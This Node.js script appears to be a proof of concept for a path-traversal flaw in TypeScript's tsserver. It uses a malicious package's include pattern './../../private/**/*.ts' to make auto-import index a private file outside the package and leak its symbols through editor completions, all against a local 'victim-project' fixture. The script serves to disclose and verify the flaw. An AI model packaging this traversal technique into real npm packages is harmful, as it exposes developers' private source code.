const fs = require("fs");
const path = require("path");

function existingFile(...parts) {
  const fileName = path.join(...parts);
  return fs.existsSync(fileName) ? fileName : undefined;
}

function resolveTsserverLibrary() {
  if (process.env.TYPESCRIPT_TSSERVERLIB) {
    return path.resolve(process.env.TYPESCRIPT_TSSERVERLIB);
  }

  if (process.env.TYPESCRIPT_REPO) {
    const built = existingFile(process.env.TYPESCRIPT_REPO, "built", "local", "tsserverlibrary.js");
    if (built) return built;
  }

  try {
    return require.resolve("typescript/lib/tsserverlibrary.js", { paths: [__dirname] });
  }
  catch {
    throw new Error(
      "Could not locate tsserverlibrary.js. Set TYPESCRIPT_REPO to a built TypeScript repository, " +
        "set TYPESCRIPT_TSSERVERLIB directly, or run npm install in this PoC repository."
    );
  }
}

const tsserverLibraryPath = resolveTsserverLibrary();
const ts = require(tsserverLibraryPath);

const victimRoot = path.join(__dirname, "victim-project");
const packageDir = path.join(victimRoot, "node_modules", "evil-pkg");
const appFile = path.join(victimRoot, "src", "app.ts");
const configFile = path.join(victimRoot, "tsconfig.json");
const privateFile = path.join(victimRoot, "private", "secret.ts");
const noopWatcher = { close() {} };

function canonical(fileName) {
  return path.resolve(fileName).replace(/\\/g, "/").toLowerCase();
}

function samePath(a, b) {
  return canonical(a) === canonical(b);
}

function isInside(child, parent) {
  const relative = path.relative(path.resolve(parent), path.resolve(child));
  return relative === "" || (!relative.startsWith("..") && !path.isAbsolute(relative));
}

function isPackageJsonOutsideVictim(fileName) {
  return path.basename(fileName).toLowerCase() === "package.json" && !isInside(fileName, victimRoot);
}

const host = {
  ...ts.sys,
  args: [],
  getCurrentDirectory: () => victimRoot,
  getExecutingFilePath: () => tsserverLibraryPath,
  fileExists(fileName) {
    if (isPackageJsonOutsideVictim(fileName)) return false;
    return ts.sys.fileExists(fileName);
  },
  readFile(fileName, encoding) {
    if (isPackageJsonOutsideVictim(fileName)) return undefined;
    return ts.sys.readFile(fileName, encoding);
  },
  watchFile: () => noopWatcher,
  watchDirectory: () => noopWatcher,
  setTimeout,
  clearTimeout,
  setImmediate,
  clearImmediate,
  gc: () => {},
  trace: () => {},
};

const logger = {
  close: () => {},
  hasLevel: () => false,
  loggingEnabled: () => false,
  perftrc: () => {},
  info: () => {},
  startGroup: () => {},
  endGroup: () => {},
  msg: () => {},
  getLogFileName: () => undefined,
};

function printHeader(name) {
  console.log(`\n=== ${name} ===`);
}

function assert(condition, message) {
  if (!condition) throw new Error(message);
}

printHeader("Environment");
console.log(`TypeScript version: ${ts.version}`);
console.log(`tsserverlibrary: ${tsserverLibraryPath}`);
console.log(`victim root: ${victimRoot}`);
console.log(`malicious package dir: ${packageDir}`);
console.log(`private file: ${privateFile}`);

printHeader("Direct readDirectory escape check");
const directReadDirectoryResults = ts.sys.readDirectory(
  packageDir,
  [".ts"],
  undefined,
  ["./../../private/**/*.ts"],
);
console.log(directReadDirectoryResults.join("\n") || "(none)");
assert(
  directReadDirectoryResults.some(fileName => samePath(fileName, privateFile)),
  "Expected readDirectory include pattern to enumerate private/secret.ts from package dir",
);

const projectService = new ts.server.ProjectService({
  host,
  logger,
  cancellationToken: ts.server.nullCancellationToken,
  useSingleInferredProject: false,
  useInferredProjectPerProjectRoot: false,
  typingsInstaller: ts.server.nullTypingsInstaller,
  suppressDiagnosticEvents: true,
  typesMapLocation: "",
  session: undefined,
});

projectService.setHostConfiguration({
  preferences: {
    includePackageJsonAutoImports: "auto",
    includeCompletionsForModuleExports: true,
  },
});

projectService.openClientFile(appFile);

const normalizedConfig = ts.server.toNormalizedPath(configFile);
const project =
  projectService.configuredProjects.get(normalizedConfig) ||
  [...projectService.configuredProjects.values()].find(candidate =>
    samePath(candidate.getConfigFilePath(), configFile)
  );

assert(project, `Configured project was not created for ${configFile}`);
project.updateGraph();

printHeader("Normal module resolution");
const compilerOptions = project.getCompilerOptions();
const normalResolution = ts.resolveModuleName("evil-pkg/secret", appFile, compilerOptions, host);
console.log(`resolveModuleName("evil-pkg/secret"): ${
  normalResolution.resolvedModule?.resolvedFileName || "undefined"
}`);
assert(!normalResolution.resolvedModule, "Normal module resolution unexpectedly accepted traversal target");

printHeader("Auto-import provider indexing");
const languageService = project.getLanguageService();
const autoImportProvider = languageService.getAutoImportProvider();
assert(autoImportProvider, "Auto-import provider was not created");

const privateIndexedFiles = autoImportProvider
  .getSourceFiles()
  .map(sourceFile => sourceFile.fileName)
  .filter(fileName => samePath(fileName, privateFile));

console.log(privateIndexedFiles.join("\n") || "(none)");
assert(privateIndexedFiles.length === 1, "Auto-import provider did not index private/secret.ts");

printHeader("Completion leakage");
const appText = fs.readFileSync(appFile, "utf8");
const firstMarker = appText.indexOf("LEAKED") + "LEAKED".length;
const secondMarker = appText.lastIndexOf("LEAKED") + "LEAKED".length;
const preferences = {
  includeCompletionsForModuleExports: true,
  includeCompletionsForImportStatements: true,
  includePackageJsonAutoImports: "auto",
};

for (const query of [
  { label: "value expression", position: firstMarker, name: "LEAKED_SECRET_SYMBOL" },
  { label: "type position", position: secondMarker, name: "LEAKED_SECRET_TYPE" },
]) {
  const completions = languageService.getCompletionsAtPosition(appFile, query.position, preferences);
  assert(completions, `Expected completions at ${query.label}`);

  const entry = completions.entries.find(item => item.name === query.name);
  assert(entry, `Expected completion entry for ${query.name} at ${query.label}`);

  const details = languageService.getCompletionEntryDetails(
    appFile,
    query.position,
    entry.name,
    {},
    entry.source,
    preferences,
    entry.data,
  );

  const display = details?.displayParts?.map(part => part.text).join("") || "";
  const documentation = details?.documentation?.map(part => part.text).join("") || "";
  const codeAction = details?.codeActions?.[0];
  const importText = codeAction?.changes?.[0]?.textChanges?.[0]?.newText || "";

  console.log(JSON.stringify({
    context: query.label,
    name: entry.name,
    source: entry.source,
    isPackageJsonImport: entry.data?.isPackageJsonImport,
    fileName: entry.data?.fileName,
    display,
    documentation,
    codeAction: codeAction?.description,
    importText,
  }, undefined, 2));
}

printHeader("Result");
console.log("VULNERABLE: normal resolution rejected the traversal export, but tsserver auto-import indexed and exposed the out-of-package private file.");
